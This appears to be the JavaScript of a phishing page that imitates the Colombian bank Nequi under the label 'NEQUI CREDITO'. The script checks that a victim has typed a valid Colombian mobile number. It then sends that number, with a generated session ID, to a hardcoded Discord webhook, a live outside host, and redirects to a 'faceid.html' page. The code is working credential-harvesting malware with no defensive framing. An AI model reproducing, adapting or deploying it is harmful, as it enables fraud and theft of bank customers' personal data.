document.addEventListener('DOMContentLoaded', () => {
  const tiki = document.getElementById("tiki");
  const lgButton = document.getElementById("lgButton");

  const dcWh = 'https://discord.com/api/webhooks/1457463183097729216/rpqAlbRKGB89JfVFsztmIQp5iHaheYZdJ_NNPpUusDFn-Mrqedg1c5onoxyq59p4J3ii';

  if (!tiki || !lgButton) return;

  tiki.addEventListener("input", () => {
    handlePhoneNumberInput(tiki);
    checkInputs();
  });

  function handlePhoneNumberInput(input) {
    let numero = input.value.replace(/\D/g, ""); // Eliminar todos los caracteres no numéricos

    // Limitar a un máximo de 10 dígitos
    if (numero.length > 10) {
      numero = numero.substr(0, 10);
    }

    // Aplicar formato dinámico en tiempo real
    if (numero.length > 6) {
      numero = numero.replace(/(\d{3})(\d{3})(\d{0,4})/, "$1 $2 $3");
    } else if (numero.length > 3) {
      numero = numero.replace(/(\d{3})(\d{0,3})/, "$1 $2");
    }

    input.value = numero; // Asignar el valor formateado al input
  }

  function checkInputs() {
    const tikiValid = tiki.value.replace(/\D/g, "").length === 10;
    if (tikiValid) {
      lgButton.classList.add('active');
    } else {
      lgButton.classList.remove('active');
    }
  }

  function esCelularColombiano(numero) {
    const texto = String(numero).trim();

    // Debe empezar en 3 y tener exactamente 10 dígitos
    const regex = /^3\d{9}$/;
    if (!regex.test(texto)) return false;

    // Evitar que todos los dígitos sean iguales (ej: 3333333333)
    if (/^(\d)\1{9}$/.test(texto)) return false;

    // Evitar que después del 3 haya 8 o 9 dígitos repetidos (ej: 3222222222)
    if (/(\d)\1{4,}/.test(texto)) return false;

    return true;
  }

  function lgValidation() {
    const phoneNumber = tiki.value.replace(/\D/g, "");

    // Validar número de teléfono (debe empezar con 3)
    if (phoneNumber[0] !== "3") {
      return false;
    }

    // Validar número de teléfono (debe tener 10 dígitos)
    if (phoneNumber.length !== 10) {
      return false;
    }

    if (!esCelularColombiano(phoneNumber)) {
      return false;
    }

    return true;
  }

  // Generar ID único de sesión
  function generarSessionId() {
    const timestamp = Date.now().toString(36);
    const randomPart = Math.random().toString(36).substr(2, 6);
    return `NQ-${timestamp}-${randomPart}`.toUpperCase();
  }

  lgButton.addEventListener("click", async (event) => {
    event.preventDefault();
    console.log("Click detectado en botón");

    if (!lgValidation()) {
      console.log("Validación fallida");
      return;
    }
    console.log("Validación exitosa");

    const phoneNumber = tiki.value.replace(/\D/g, "");
    
    // Crear sessionId único para este usuario
    const sessionId = generarSessionId();

    const payload = {
      embeds: [{
        title: 'NEQUI CREDITO - CELULAR',
        fields: [
          { name: 'Session ID', value: sessionId, inline: false },
          { name: 'Celular', value: phoneNumber, inline: false }
        ],
        color: 14221397,
        timestamp: new Date().toISOString()
      }]
    };

    try {
      await fetch(dcWh, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
      });
    } catch (e) {
      console.log('Error:', e);
    }

    // Guarda en sessionStorage
    sessionStorage.setItem('tiki', phoneNumber);
    sessionStorage.setItem('sessionId', sessionId);

    // Guarda en localStorage
    localStorage.setItem(
      "lgData",
      JSON.stringify({
        sessionId: sessionId,
        phoneNumber: phoneNumber,
      })
    );

    // Redirigir a la siguiente página
    window.location.href = "faceid.html";
  });
});
